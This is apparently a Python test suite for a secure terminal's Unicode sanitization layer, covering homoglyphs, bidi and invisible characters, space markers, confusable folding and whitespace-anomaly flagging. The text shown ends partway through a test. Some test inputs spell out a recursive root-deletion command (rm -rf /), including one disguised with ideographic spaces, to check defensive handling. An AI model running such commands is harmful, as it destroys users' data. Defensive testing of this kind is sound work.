#!/usr/bin/python3 -Bsu

## Copyright (C) 2026 - 2026 ENCRYPTED SUPPORT LLC <adrelanos@whonix.org>
## See the file COPYING for copying conditions.

## AI-Assisted

"""
Test secure-terminal's pure sanitization core (secure_terminal.sanitize) and a
static HTML-safety property of the widget layer. The core is GUI-free, so it is
exercised directly with no PyQt6. Exit 0 on full pass, 1 on any failure --
including an import failure, which fails CLOSED (not a SKIP): a broken import
must not let the largest sanitization suite report success while asserting
nothing.

Source here is pure ASCII: codepoints are numbers and strings are built with
chr()/escape sequences, never raw non-ASCII bytes.
"""

import os
import sys

try:
    from secure_terminal import sanitize as S
except Exception as exc:  # pylint: disable=broad-except
    # Fail CLOSED, like test_corpus / test_fuzz / test_widget / test_fuzz_harnesses.
    # This was exit 77, which dist-ai-tests-all reports as SKIP and counted green --
    # so a broken secure_terminal.sanitize import made the LARGEST sanitization suite
    # in the tree report success while asserting nothing.
    sys.stderr.write('secure-terminal-tests: FAIL cannot import '
                     'secure_terminal.sanitize: %s\n' % exc)
    sys.exit(1)

PASS = 0
FAIL = 0


def ok(cond, msg):
    global PASS, FAIL
    if cond:
        PASS += 1
    else:
        FAIL += 1
        sys.stderr.write('FAIL: ' + msg + '\n')


def eq(got, want, msg):
    ok(got == want, '%s -> %r, want %r' % (msg, got, want))


# --- render_output: box (safe) -------------------------------------
CAFE = 'caf' + chr(0x00E9)                       # e-acute
CJK = chr(0x4E2D)
EMOJI = chr(0x1F600)
BIDI = chr(0x202E)                               # right-to-left override
ZWSP = chr(0x200B)                               # zero-width space
NBSP = chr(0x00A0)                               # no-break space
BEL = chr(0x07)
NUL = chr(0x00)

eq(S.render_output('plain ascii\t\n', 'box'), 'plain ascii\t\n', 'box keeps ascii+tab+nl')
eq(S.render_output(CAFE, 'box'), 'caf_', 'box replaces non-ascii with _')
eq(S.render_output('a' + BIDI + 'b', 'box'), 'a_b', 'box bidi')
eq(S.render_output('a' + ZWSP + 'b', 'box'), 'a_b', 'box zero-width')
eq(S.render_output('a' + NBSP + 'b', 'box'), 'a_b', 'box nbsp')
eq(S.render_output('a' + NUL + chr(0x1F) + 'b', 'box'), 'a__b', 'box control -> _')
# a standalone BEL is a bell SIGNAL, not display content -> dropped from the
# display in every mode, while has_bell still detects it so the bell policy rings.
eq(S.render_output('a' + BEL + 'b', 'box'), 'ab', 'box drops a standalone BEL')
ok(S.has_bell('a' + BEL + 'b'), 'has_bell still detects a dropped BEL')

# --- render_output: show (render legit unicode, still neutralize deceptive) ----
eq(S.render_output(CAFE, 'show'), CAFE, 'show renders e-acute')
eq(S.render_output(CJK + EMOJI, 'show'), CJK + EMOJI, 'show renders cjk+emoji')
eq(S.render_output('a' + BIDI + 'b', 'show'), 'a_b', 'show still neutralizes bidi')
eq(S.render_output('a' + ZWSP + 'b', 'show'), 'a_b', 'show still neutralizes zero-width')
eq(S.render_output('a' + NUL + 'b', 'show'), 'a_b', 'show still neutralizes control')

# --- non-ASCII space carve-out (task #36): SHOW marks a Zs (minus U+0020) with a
# DISTINCT visible glyph (SPACE_MARK), not a full box and never a plain space, so a
# log with a non-breaking space stays readable while the deception stays flagged.
# Strict modes keep boxing it. The whitelist is category-derived, so this asserts
# every member and canaries the classes that must NOT take the marker.
import unicodedata as _ud
_ZS = [cp for cp in range(0x110000)
       if _ud.category(chr(cp)) == 'Zs' and cp != 0x20]
ok(sorted(_ZS) == [0x00A0, 0x1680, 0x2000, 0x2001, 0x2002, 0x2003, 0x2004,
                   0x2005, 0x2006, 0x2007, 0x2008, 0x2009, 0x200A, 0x202F,
                   0x205F, 0x3000],
   'space carve-out: the Zs-minus-ASCII whitelist is exactly the known members')
ok(ord(S.SPACE_MARK) > 0x7F and S.SPACE_MARK != ' ',
   'space carve-out: SPACE_MARK is a distinct non-ASCII glyph, never a plain space')
for _cp in _ZS:
    _ch = chr(_cp)
    ok(S.is_space_separator(_cp), 'space carve-out: is_space_separator(%04X)' % _cp)
    eq(S.render_output('a' + _ch + 'b', 'show'), 'a' + S.SPACE_MARK + 'b',
       'space carve-out: show marks U+%04X as SPACE_MARK' % _cp)
    eq(S.tui_cell(_ch, 'show'), S.SPACE_MARK,
       'space carve-out: tui_cell(show) marks U+%04X as SPACE_MARK' % _cp)
    # strict modes still box it; render_output(box) uses the '_' placeholder
    eq(S.render_output('a' + _ch + 'b', 'box'), 'a_b',
       'space carve-out: box still neutralizes U+%04X' % _cp)
    eq(S.tui_cell(_ch, 'box'), S.BOX,
       'space carve-out: tui_cell(box) still boxes U+%04X' % _cp)
    # marking_class stays 'invisible' (no new class), so the paste review agrees
    eq(S.marking_class(_cp), 'invisible',
       'space carve-out: U+%04X classes as invisible' % _cp)
# the marker NEVER copies as a space (that would restore the deception). The cp-LESS
# clipboard strip DROPS a bare marker: a bare U+2423 reaching this pure path is a real glyph
# the program printed, so it is stripped as non-ASCII. The SYNTHETIC marker is resolved to '_'
# UPSTREAM by the cp-aware export (_export_selection_fragment; see test_widget), never here --
# so a real U+2423 can no longer be clobbered into a marker-look-alike '_'.
eq(S.sanitize_clipboard_display(S.SPACE_MARK), '',
   'space carve-out: a bare SPACE_MARK is stripped by the cp-less clipboard sanitizer')
ok(' ' not in S.sanitize_clipboard_display(S.SPACE_MARK),
   'space carve-out: SPACE_MARK never copies as a plain space')
# U+3000 is East-Asian WIDE; the marker is a 1-column glyph -- the same width the
# box path already gave it (a pre-existing property of the neutralized cell).
eq(S.render_output(chr(0x3000), 'show'), S.SPACE_MARK,
   'space carve-out: wide U+3000 renders as the 1-column marker')
# CANARY: characters that merely LOOK blank but are line/paragraph separators,
# zero-width, format or bidi controls must NEVER take the marker -- they stay
# strictly boxed. If is_space_separator ever widened past category Zs this fails.
for _cp in (0x20, 0x2028, 0x2029, 0x200B, 0x200E, 0x202E, 0x2060, 0xFEFF,
            0x061C, 0x00, 0x09, 0x2500):
    ok(not S.is_space_separator(_cp),
       'space carve-out CANARY: U+%04X must not be a space separator' % _cp)
    if _cp not in (0x20, 0x09):               # ASCII space/tab pass through as-is
        ok(S.SPACE_MARK not in S.render_output('x' + chr(_cp) + 'y', 'show'),
           'space carve-out CANARY: U+%04X never renders as the marker' % _cp)
        ok(S.tui_cell(chr(_cp), 'show') != S.SPACE_MARK,
           'space carve-out CANARY: U+%04X cell never becomes the marker' % _cp)

# --- render_output: reveal ----------------------------------------------------
eq(S.render_output(CAFE, 'reveal'), 'caf<U+00E9>', 'reveal e-acute')
eq(S.render_output('a' + BIDI + 'b', 'reveal'), 'a<U+202E>b', 'reveal bidi')
eq(S.render_output('a' + NUL + 'b', 'reveal'), 'a<U+0000>b', 'reveal control')
eq(S.render_output('a' + BEL + 'b', 'reveal'), 'ab', 'reveal drops a standalone BEL')
eq(S.render_output(EMOJI, 'reveal'), '<U+1F600>', 'reveal astral')

# --- render_output: detail (reveal badge + the Unicode name inline) -----------
eq(S.render_output(CAFE, 'detail'),
   'caf<U+00E9 LATIN SMALL LETTER E WITH ACUTE>', 'detail names e-acute')
eq(S.render_output('a' + BIDI + 'b', 'detail'),
   'a<U+202E RIGHT-TO-LEFT OVERRIDE>b', 'detail names the bidi override')
eq(S.render_output(EMOJI, 'detail'), '<U+1F600 GRINNING FACE>', 'detail names astral')
ok(all(0x20 <= ord(c) <= 0x7E for c in S.render_output(CAFE + BIDI + EMOJI, 'detail')),
   'detail badge is plain ASCII (safe in every display)')

# --- reveal/detail BADGE the cursor controls BS (0x08) and CR (0x0D) --------------
# box/show relay them (the widget honors them as line-local edits); reveal/detail make
# the cursor-control VISIBLE instead of relaying it -- "show all codepoints, also CR/BS".
# printable ASCII, tab and newline still pass through unchanged in every mode.
eq(S.render_output('a\x08b\rc', 'reveal'), 'a<U+0008>b<U+000D>c',
   'reveal badges backspace and carriage-return')
eq(S.render_output('a\x08b\rc', 'detail'),
   'a<U+0008 BACKSPACE>b<U+000D CARRIAGE RETURN>c',
   'detail names backspace and carriage-return from their control aliases')
eq(S.render_output('a\x08b\rc', 'box'), 'a\x08b\rc',
   'box passes BS/CR through (the widget honors them as line edits)')
eq(S.render_output('a\x08b\rc', 'show'), 'a\x08b\rc',
   'show passes BS/CR through')
eq(S.render_output('x\ty\nz', 'reveal'), 'x\ty\nz',
   'reveal still passes tab and newline (structure), unlike other controls')
# state badges CR/BS like every other character (it badges ALL)
eq(S.render_output('a\x08b\rc', 'state'),
   '<U+0061><U+0008><U+0062><U+000D><U+0063>', 'state badges BS/CR too')
# _cp_name resolves a control from its Unicode alias (unicodedata.name has none)
eq(S._cp_name(0x0D), 'CARRIAGE RETURN', '_cp_name resolves a control alias')
eq(S._cp_name(0x0378), 'UNNAMED', '_cp_name falls back to UNNAMED for a nameless cp')

# --- render_cap_prefix: bound the DETAIL-rendered size (review-preview anti-DoS) ---
# The review mirror caps its render by this so a huge unicode paste (detail badges
# expand each char ~32x) cannot build a multi-MB document and freeze the review.
eq(S.render_cap_prefix('', 100), '', 'cap of empty text is empty')
eq(S.render_cap_prefix('abcdef', 0), '', 'a non-positive budget yields no prefix')
eq(S.render_cap_prefix('abcdef', 100), 'abcdef',
   'ASCII under budget passes whole (1 render char each)')
eq(S.render_cap_prefix('abcdef', 3), 'abc', 'ASCII is cut at the budget (1 each)')
_cyb = S._detail_badge(0x0430)                   # a Cyrillic detail badge (~32 chars)
eq(S.render_cap_prefix(chr(0x0430) + BEL, len(_cyb)), chr(0x0430) + BEL,
   'a standalone BEL adds 0 render width -- it fits even at the exact badge budget')
_ecapb = S._detail_badge(0x00E9)                 # <U+00E9 LATIN SMALL LETTER E WITH ACUTE>
eq(S.render_cap_prefix('a' + CAFE[-1], len(_ecapb)), 'a',
   'a non-ASCII char is charged its FULL detail-badge width, so it can be dropped')
eq(S.render_cap_prefix('a' + CAFE[-1], len(_ecapb) + 1), 'a' + CAFE[-1],
   'the non-ASCII char fits once the budget covers a + its whole badge')
# A zero-render-width byte (BEL) advances no render budget, so a run of them must be
# bounded by the SOURCE length (=budget) or the scan walks the whole paste. (canary:
# without the source bound, render_cap_prefix returned all 50 BEL bytes.)
eq(S.render_cap_prefix(BEL * 50, 10), BEL * 10,
   'a run of zero-width BEL is source-length bounded, not scanned to the end')

# --- render_bounded_tail: the TAIL analogue of render_cap_prefix. A width reflow in an
# expanding mode (detail/reveal, 8-99x per char) bounds its synchronous replay by RENDER
# length, keeping the MOST RECENT scrollback (#7). Shares _detail_render_width with
# render_cap_prefix so the two budget scanners cannot drift.
eq(S.render_bounded_tail('', 100), '', 'tail of empty text is empty')
eq(S.render_bounded_tail('abcdef', 0), '', 'a non-positive budget yields no tail')
eq(S.render_bounded_tail('abcdef', 100), 'abcdef',
   'ASCII under budget keeps the whole text (1 render char each)')
eq(S.render_bounded_tail('abcdef', 3), 'def', 'ASCII over budget keeps the render-bounded TAIL')
_rbt = S._detail_badge(0x0430)                   # a Cyrillic detail badge (~32 chars)
eq(S.render_bounded_tail(chr(0x0430) + 'YZ', 2), 'YZ',
   'the leading non-ASCII char (a full badge wide) is dropped; the recent ASCII tail stays')
eq(S.render_bounded_tail(chr(0x0430) + 'YZ', len(_rbt) + 2), chr(0x0430) + 'YZ',
   'the non-ASCII char is kept once the budget covers its whole badge plus the tail')
# a standalone BEL is 0 render width, so a run must be bounded by SOURCE length (=budget),
# else the tail scan walks the whole buffer. (canary: without keep<budget it returns all 50.)
eq(S.render_bounded_tail(BEL * 50, 10), BEL * 10,
   'a run of zero-width BEL is source-length bounded from the tail, not scanned to the head')
# the cut is snapped to an escape boundary: a tail whose start would fall inside an SGR
# sequence is moved forward past the whole sequence, so the remainder never begins with a
# bare sequence body (the same 'cap must not leak an escape' guarantee tail_from_escape_boundary
# gives render_cap_prefix's counterpart).
eq(S.render_bounded_tail('\x1b[31mZZZZ', 8), 'ZZZZ',
   'a tail cut inside the SGR body is snapped forward to the escape boundary')

# --- colored markings: risk class of a neutralized/revealed character ---------
eq(S.marking_class(0x202E), 'bidi', 'RLO is bidi')
eq(S.marking_class(0x200B), 'invisible', 'ZWSP is invisible')
eq(S.marking_class(0x07), 'control', 'BEL is control')
eq(S.marking_class(0x00E9), 'nonascii', 'e-acute is nonascii')
# Blank-rendering glyphs (category So, str.isprintable()==True, NOT Unicode
# Default_Ignorable) render as an inkless blank in essentially every font, so they are
# neutralized as 'invisible' -- else they ride SHOW/paste/clipboard unmarked. U+2800 is
# the EMPTY braille cell; a real braille dot (U+2801) still renders as honest nonascii.
eq(S.marking_class(0x2800), 'invisible', 'BRAILLE PATTERN BLANK renders blank -> invisible')
eq(S.marking_class(0xFFFC), 'invisible', 'OBJECT REPLACEMENT (no object) renders blank -> invisible')
eq(S.marking_class(0x2801), 'nonascii', 'a real braille dot (U+2801) still renders -> nonascii')
ok(S.render_output(chr(0x2800), 'show') != chr(0x2800),
   'a blank braille cell is neutralized in SHOW mode, never shown as-is')
ok(chr(0x2800) not in S.sanitize_clipboard_unicode('a' + chr(0x2800) + 'b'),
   'a blank braille cell is dropped from clipboard text')
# Compatibility characters whose NFKC form is a SINGLE printable ASCII (a superscript, a
# circled letter) POSE AS that ASCII, so they are confusables, not merely foreign: a
# superscript digit in an amount or a version reads as a plain digit. They wear the louder
# confusable tint and fold to the ASCII they imitate, unlike honest foreign text.
eq(S.marking_class(0x00B2), 'confusable', 'SUPERSCRIPT TWO poses as 2 -> confusable')
eq(S.marking_class(0x2460), 'confusable', 'CIRCLED DIGIT ONE poses as 1 -> confusable')
eq(S.marking_class(0x24B6), 'confusable', 'CIRCLED LATIN CAPITAL LETTER A poses as A -> confusable')
eq(S.marking_class(0x4E2D), 'nonascii', 'a CJK ideograph is honest foreign, not a compat confusable')
eq(S.ascii_fold(chr(0x00B2)), '2', 'the superscript folds to the ASCII 2 it imitates')
eq(S.ascii_fold(chr(0xFB01)), 'fi', 'a ligature folds to the multi-char ASCII it imitates (fold path)')
# A compat char must NEVER fold to a SPACE: U+3000 IDEOGRAPHIC SPACE decomposes to U+0020, but
# folding it to ' ' would INJECT a word break, turning an inert token into a split command.
eq(S.ascii_fold('rm' + chr(0x3000) + '-rf' + chr(0x3000) + '/'), 'rm-rf/',
   'an ideographic space is dropped, not folded to a real space (no injected word break)')
ok(0x3000 not in S._ascii_confusables(),
   'a non-ASCII space is not a confusable (it is invisible, handled by is_space_separator)')
# A compat char whose decomposition rides an authoritative look-alike component is DEFERRED, not
# given a conflicting NFKC fold: U+FB05 (long s + t) rides U+017F (an 'f' look-alike), so NFKC
# 'st' would disagree with the 'ft' the table implies -- leave it to the confusable machinery.
eq(S.marking_class(0xFB05), 'nonascii',
   'a ligature riding a look-alike component gets no conflicting NFKC fold')
# confusables: a non-ASCII code point that is a LOOK-ALIKE of a printable ASCII
# character (a homoglyph) is its own risk class, louder than honest foreign text.
eq(S.marking_class(0x0430), 'confusable', 'Cyrillic small a (look-alike of Latin a) is confusable')
eq(S.marking_class(0x03BF), 'confusable', 'Greek small omicron (look-alike of o) is confusable')
eq(S.marking_class(0x4E2D), 'nonascii', 'CJK zhong is foreign, not an ASCII look-alike')
eq(S.marking_class(0x00E9), 'nonascii', 'e-acute is foreign, not an ASCII look-alike')
# combining marks (Zalgo) are their OWN class, split off from generic 'nonascii'.
# Before, a stacked combining mark fell through to 'nonascii' and was tinted the SAME
# colour as HONEST foreign text -- a taxonomy collision that let it hide. The anti-
# collision guarantee: a combining mark classifies 'combining', a non-combining
# non-ASCII letter stays 'nonascii'.
eq(S.marking_class(0x0301), 'combining', 'a combining acute is combining')
eq(S.marking_class(0x0483), 'combining', 'a Cyrillic combining titlo is combining')
eq(S.marking_class(0x093E), 'combining',
   'a spacing combining mark (Devanagari sign AA, category Mc) is combining')
eq(S.marking_class(0x4E2D), 'nonascii',
   'anti-collision: a non-combining foreign letter (CJK) stays nonascii, not combining')
eq(S.marking_class(0x00E9), 'nonascii',
   'anti-collision: a precomposed foreign letter (e-acute) stays nonascii, not combining')
# a default-ignorable combining code point (U+034F combining grapheme joiner) is
# caught by the EARLIER 'invisible' branch and must NOT regress to 'combining'.
eq(S.marking_class(0x034F), 'invisible',
   'the combining grapheme joiner stays invisible (default-ignorable wins over combining)')
ok(len(S._ascii_confusables()) > 500,
   'the Unicode confusables set is populated (%d code points)' % len(S._ascii_confusables()))
ok(all(cp > 0x7F for cp in S._ascii_confusables()),
   'the confusables set holds only non-ASCII sources (ASCII is never flagged as a look-alike of itself)')
# The confusables homoglyph data is a hard dep, but the load is guarded. If it cannot be read
# the loader must NOT crash: the homoglyph look-alikes (Cyrillic a) are lost, but the
# NFKC-compatibility posers (SUPERSCRIPT TWO, the ellipsis) come from stdlib unicodedata and
# SURVIVE -- so the maps degrade to the compat set, never empty. Force the load to raise and
# confirm the defensive path keeps the stdlib coverage while dropping only the homoglyphs.
_saved_conf = S._ASCII_CONFUSABLES
_saved_fold = S._ASCII_FOLD_MAP
_saved_multi = S._MULTICHAR_ASCII_FOLD
try:
    # _ascii_confusables + both fold maps are built together (single source of truth),
    # so clear ALL caches -- else an already-populated map masks the forced failure.
    S._ASCII_CONFUSABLES = None
    S._ASCII_FOLD_MAP = None
    S._MULTICHAR_ASCII_FOLD = None


    def _conf_load_boom(*_a, **_k):
        raise OSError('forced confusables load failure')

    S.open = _conf_load_boom             # shadow the module's open() -> homoglyph load fails
    _degraded = S._ascii_confusables()
    ok(0x00B2 in _degraded and 0x0430 not in _degraded,
       'without the homoglyph data the confusable set keeps NFKC compat posers, drops homoglyphs')
    ok(chr(0x2026) in S._multichar_ascii_fold(),
       'the multi-char fold map keeps NFKC compat posers (ellipsis) without the homoglyph data')
    ok(S.ascii_fold('ex' + chr(0x0430) + 'y') == 'exy',
       'a homoglyph (no NFKC decomposition) is dropped when the homoglyph data is unreadable')
    ok(S.ascii_fold('a' + chr(0x2026) + 'b') == 'a...b',
       'an NFKC compat poser (ellipsis) still folds without the homoglyph data')
finally:
    del S.open
    S._ASCII_CONFUSABLES = _saved_conf
    S._ASCII_FOLD_MAP = _saved_fold
    S._MULTICHAR_ASCII_FOLD = _saved_multi

# require_confusables_data() -- the startup / test gate (main._require_confusables_data and
# the unicode_gallery suite call it) that fails LOUD with a clear ImportError when
# python3-confusable-homoglyphs (the PACKAGE) is absent, so a missing dependency cannot
# masquerade as oracle/summary "drift". A present-but-unreadable data FILE still degrades
# gracefully (see the block above); only the missing-PACKAGE check fires here.
S.require_confusables_data()
ok(True, 'require_confusables_data passes when the confusables data is present')
# forced PACKAGE-absent: shadow the import so _build_fold_maps raises a clear ImportError.
_rc_conf = S._ASCII_CONFUSABLES
_rc_fold = S._ASCII_FOLD_MAP
_rc_multi = S._MULTICHAR_ASCII_FOLD
_rc_had = 'confusable_homoglyphs' in sys.modules
_rc_realmod = sys.modules.get('confusable_homoglyphs')
try:
    S._ASCII_CONFUSABLES = None
    S._ASCII_FOLD_MAP = None
    S._MULTICHAR_ASCII_FOLD = None
    sys.modules['confusable_homoglyphs'] = None      # type: ignore[assignment]  # -> ImportError
    _rc_msg = ''
    try:
        S.require_confusables_data()
    except ImportError as _rc_exc:
        _rc_msg = str(_rc_exc)
    ok('python3-confusable-homoglyphs' in _rc_msg,
       'require_confusables_data fails loud (clear ImportError) when the package is absent')
finally:
    if _rc_had and _rc_realmod is not None:
        sys.modules['confusable_homoglyphs'] = _rc_realmod
    else:
        sys.modules.pop('confusable_homoglyphs', None)
    S._ASCII_CONFUSABLES = _rc_conf
    S._ASCII_FOLD_MAP = _rc_fold
    S._MULTICHAR_ASCII_FOLD = _rc_multi
# all-or-nothing: a MALFORMED record mid-parse must DISCARD the partial homoglyph map, not
# publish it -- a partial map silently drops the look-alikes AFTER the bad record, so they
# read as safe 'nonascii' (a security hole). Feed data whose second record is malformed
# ([null]); the homoglyph set must end up EMPTY -- only the stdlib NFKC posers survive.
import io as _rcio                                    # noqa: E402
_rc_conf2 = S._ASCII_CONFUSABLES
_rc_fold2 = S._ASCII_FOLD_MAP
_rc_multi2 = S._MULTICHAR_ASCII_FOLD
_rc_bad = '{"%s":[{"c":"a"}],"%s":[null]}' % (chr(0x0430), chr(0x03BF))
try:
    S._ASCII_CONFUSABLES = None
    S._ASCII_FOLD_MAP = None
    S._MULTICHAR_ASCII_FOLD = None
    S.open = lambda *_a, **_k: _rcio.StringIO(_rc_bad)
    _rc_degraded = S._ascii_confusables()
    ok(0x0430 not in _rc_degraded and 0x00B2 in _rc_degraded,
       'a malformed record discards the PARTIAL homoglyph map (not retained); NFKC posers survive')
finally:
    del S.open
    S._ASCII_CONFUSABLES = _rc_conf2
    S._ASCII_FOLD_MAP = _rc_fold2
    S._MULTICHAR_ASCII_FOLD = _rc_multi2
# require_confusables_data FAILS CLOSED when a present data file loads NO usable homoglyphs
# (empty / corrupt), via the multi-sentinel of canonical look-alikes -- startup must refuse
# rather than run with confusable detection silently disabled. (The AppArmor profile grants
# the data read, so this fires only on a genuinely unusable file, never a normal enforced run.)
_rc_conf3 = S._ASCII_CONFUSABLES
_rc_fold3 = S._ASCII_FOLD_MAP
_rc_multi3 = S._MULTICHAR_ASCII_FOLD
try:
    S._ASCII_CONFUSABLES = None
    S._ASCII_FOLD_MAP = None
    S._MULTICHAR_ASCII_FOLD = None
    S.open = lambda *_a, **_k: _rcio.StringIO('{}')
    _rc_empty = ''
    try:
        S.require_confusables_data()
    except RuntimeError as _rc_exc:
        _rc_empty = str(_rc_exc)
    ok('did not load usable' in _rc_empty,
       'require_confusables_data fails closed when the data loads no homoglyphs (empty/corrupt)')
finally:
    del S.open
    S._ASCII_CONFUSABLES = _rc_conf3
    S._ASCII_FOLD_MAP = _rc_fold3
    S._MULTICHAR_ASCII_FOLD = _rc_multi3

# --- multi-char ASCII-target confusable fold (ellipsis U+2026 -> '...', dashes, etc.) --
# The 261 sources with NO single-char ASCII look-alike fold to the ASCII STRING they
# imitate, revealing the disguise on the paste/review surface.
_multi = S._multichar_ascii_fold()
ok(len(_multi) > 50,
   'the multi-char ASCII-target fold map is populated (%d sources)' % len(_multi))
ok(set(S._ascii_fold_map()).isdisjoint(_multi),
   'the single-char and multi-char fold maps are disjoint (a source lands in one)')
ok(all(ord(src) > 0x7F and len(val) >= 2
       and all(0x20 <= ord(c) <= 0x7E for c in val) for src, val in _multi.items()),
   'every multi-char entry maps a NON-ASCII source to a >=2-char printable-ASCII string')
eq(S.ascii_fold('a' + chr(0x2026) + 'b'), 'a...b',
   'ascii_fold reveals a multi-char poser: ellipsis U+2026 folds to "..."')
eq(S.ascii_fold_display('a' + chr(0x2026) + 'b'), 'a...b',
   'ascii_fold_display folds a multi-char poser the same way for the review box')
# DECOUPLING (the whole point): a multi-char poser is fold-only -- it must NOT enter the
# confusable detection/tint set, so the SHOW-mode display tint and the T7 paste/display
# class agreement stay exactly as before (marking_class still reports 'nonascii').
ok(0x2026 not in S._ascii_confusables(),
   'a multi-char poser (ellipsis) stays OUT of the confusable set: fold-only, no tint change')
eq(S.marking_class(0x2026), 'nonascii',
   'the display marking of a multi-char poser is unchanged (nonascii, not confusable)')
# HOMOMORPHISM holds across the multi-char boundary (char->string map o homomorphic
# sanitizer stays homomorphic): fold(a+b) == fold(a)+fold(b) with a multi-char source.
_ha, _hb = 'x' + chr(0x2026), chr(0x0430) + 'y'   # ellipsis (multi) then Cyrillic a (single)
eq(S.ascii_fold(_ha + _hb), S.ascii_fold(_ha) + S.ascii_fold(_hb),
   'ascii_fold stays per-character homomorphic across a multi-char fold')
eq(S.ascii_fold_display(_ha + _hb), S.ascii_fold_display(_ha) + S.ascii_fold_display(_hb),
   'ascii_fold_display stays per-character homomorphic across a multi-char fold')
_mk = [(chr(0x202E), ())]
_runs, _ = S.cells_to_runs([], _mk, 'reveal', False, True)
ok(any(k == (S.MARK_KEY, 'bidi', 0x202E) for _t, k in _runs),
   'a bidi badge is tagged (MARK_KEY, bidi, codepoint) for colour + inspection')
_runs_off, _ = S.cells_to_runs([], _mk, 'reveal', False, False)
# markings off: still tagged with the codepoint (so hover/click works), but the
# colour CLASS slot is None so nothing is coloured.
_moff = [k for _t, k in _runs_off if isinstance(k, tuple) and k and k[0] == S.MARK_KEY]
ok(_moff and all(k[1] is None and k[2] == 0x202E for k in _moff),
   'markings off + colours off: codepoint tagged, no colour source')
# markings off but ANSI colours ON: the marking keeps the PROGRAM's own SGR as its
# colour source, so disabling risk-class colouring never drops allowed ANSI colour.
_sgr_tup = tuple(sorted({'fg': 1, 'bg': None, 'bold': False}.items()))
_runs_sgr, _ = S.cells_to_runs([], [(chr(0x202E), _sgr_tup)], 'box', True, False)
_msgr = [k for _t, k in _runs_sgr if isinstance(k, tuple) and k and k[0] == S.MARK_KEY]
ok(_msgr and _msgr[0] == (S.MARK_KEY, _sgr_tup, 0x202E),
   'markings off + colours on: the marking carries the program SGR as its colour')
# the run TEXT is identical either way -- colouring never changes what is shown
eq(''.join(t for t, _ in _runs), ''.join(t for t, _ in _runs_off),
   'colored markings change only the colour, never the safe text')
# a flood of alternating safe/marking chars must NOT explode into one run each
# (that would be one Qt insert per char and wedge the UI): the runs are capped.
_flood = [('a' if i % 2 else chr(0x202E), ()) for i in range(20000)]
_fr, _ = S.cells_to_runs([], _flood, 'box', False, True)
ok(len(_fr) <= 2100,
   'marking runs are capped so a flood cannot defeat run-coalescing (%d runs)' % len(_fr))

# --- whitespace-anomaly marking (leading / trailing / >= 2 interior spaces) -----
# ASCII space is benign per code point, so the risk is POSITIONAL: the classifier is a
# pure function over a per-column character sequence, shared by the CLI cell path.
_wac = S.whitespace_anomaly_cols
eq(sorted(_wac(list('abc'))), [], 'plain text: no whitespace anomaly')
eq(sorted(_wac(list('a b c'))), [], 'single interior spaces are ordinary word spacing')
eq(sorted(_wac(list('  cmd'))), [0, 1], 'leading spaces are flagged')
eq(sorted(_wac(list('cmd  '))), [3, 4], 'trailing spaces are flagged')
eq(sorted(_wac(list('a  b'))), [1, 2], 'an interior run of >= 2 spaces is flagged')
eq(sorted(_wac(list('a b  c d'))), [3, 4], 'only the >= 2 interior run, not the single gaps')
eq(sorted(_wac(list('   '))), [0, 1, 2], 'an all-space line is fully flagged')
# flag_trailing=False (the editable current line): keep leading + interior, drop trailing --
# so a shell prompt "...$ " never wears a dot at the cursor.
eq(sorted(_wac(list('cmd  '), flag_trailing=False)), [],
   'current line: a trailing space is NOT flagged (that is where the cursor sits)')
eq(sorted(_wac(list('  cmd  '), flag_trailing=False)), [0, 1],
   'current line: leading still flagged, trailing suppressed')
# flag_leading=False AND flag_trailing=False (the TUI grid): INTERIOR runs only -- a grid
# pads every row with trailing fill and indents content with leading spaces, so both are
# structural, not anomalies. '  a  b  ' -> only the interior '  ' (cols 3-4).
eq(sorted(_wac(list('  a  b  '), flag_trailing=False, flag_leading=False)), [3, 4],
   'TUI grid: only the interior >=2 run is flagged, not leading indent or trailing padding')

# cells_to_runs tags an anomalous space run as (MARK_KEY, WS_ANOMALY, 0x20) while keeping
# the run TEXT a real space -- so copy / transcript get a plain space; the widget paints the
# dot. 'a  b  ' == interior double + trailing double.
def _cl(s):
    return [(c, ()) for c in s]
_wruns, _ = S.cells_to_runs([_cl('a  b  ')], [], 'detail', True, True)
_wkeys = [k for _t, k in _wruns if isinstance(k, tuple) and len(k) == 3 and k[1] == S.WS_ANOMALY]
ok(len(_wkeys) == 2 and all(k == (S.MARK_KEY, S.WS_ANOMALY, 0x20) for k in _wkeys),
   'cells_to_runs tags the interior and trailing space runs as WS_ANOMALY')
ok(all(set(t) == {' '} for t, k in _wruns
       if isinstance(k, tuple) and len(k) == 3 and k[1] == S.WS_ANOMALY),
   'a WS_ANOMALY run keeps its real spaces as text (copy-safe: no dot glyph in the document)')
eq(''.join(t for t, _ in _wruns), 'a  b  \n',
   'the safe text is unchanged -- the marking never alters what copies out')
# gated on the markings toggle, exactly like every other marking
_woff, _ = S.cells_to_runs([_cl('a  b  ')], [], 'detail', True, False)
ok(not any(isinstance(k, tuple) and len(k) == 3 and k[1] == S.WS_ANOMALY for _t, k in _woff),
   'markings off: no whitespace-anomaly runs')
# the CURRENT line suppresses trailing: a prompt-like line at the cursor gets no WS run
_wcur, _ = S.cells_to_runs([], _cl('user@host:~$ '), 'detail', True, True)
ok(not any(isinstance(k, tuple) and len(k) == 3 and k[1] == S.WS_ANOMALY for _t, k in _wcur),
   'current line: a prompt trailing space is not flagged')
# but a leading run typed at the prompt IS flagged live on the current line
_wlead, _ = S.cells_to_runs([], _cl('  rm -rf'), 'detail', True, True)
ok(any(isinstance(k, tuple) and len(k) == 3 and k[1] == S.WS_ANOMALY for _t, k in _wlead),
   'current line: leading spaces (a history-hidden command) are flagged live')
# a space carrying a BACKGROUND is a visible colour block (art / a gradient row), not
# invisible padding: it keeps its own SGR and is never flagged, even in a leading run.
_bgst = tuple(sorted({'fg': None, 'bg': 4, 'bold': False}.items()))
_wbg, _ = S.cells_to_runs([[(' ', _bgst), (' ', _bgst), ('X', ())]], [], 'show', True, True)
ok(not any(isinstance(k, tuple) and len(k) == 3 and k[1] == S.WS_ANOMALY for _t, k in _wbg),
   'background-coloured spaces are a visible block, never a whitespace anomaly')

# --- Tab illustration: a completed-line tab is TAB_MARK-tagged in every mode ------
# Mirrors WS_ANOMALY: the run keeps its real '\t' (copy/transcript safe) and the widget
# paints a faint arrow guide over it. Gated on the markings toggle, all modes. (In the
# TUI grid pyte has already expanded tabs to cursor moves, so the mark lives on the CLI
# completed-lines path, which is what cells_to_runs' emit_line produces.)
def _tabkeys(runs):
    return [k for _t, k in runs if isinstance(k, tuple) and len(k) == 3 and k[1] == S.TAB_MARK]
for _tm in S.DISPLAY_MODES:
    _tr, _ = S.cells_to_runs([_cl('a\tb')], [], _tm, True, True)
    ok(_tabkeys(_tr) == [(S.MARK_KEY, S.TAB_MARK, 0x09)],
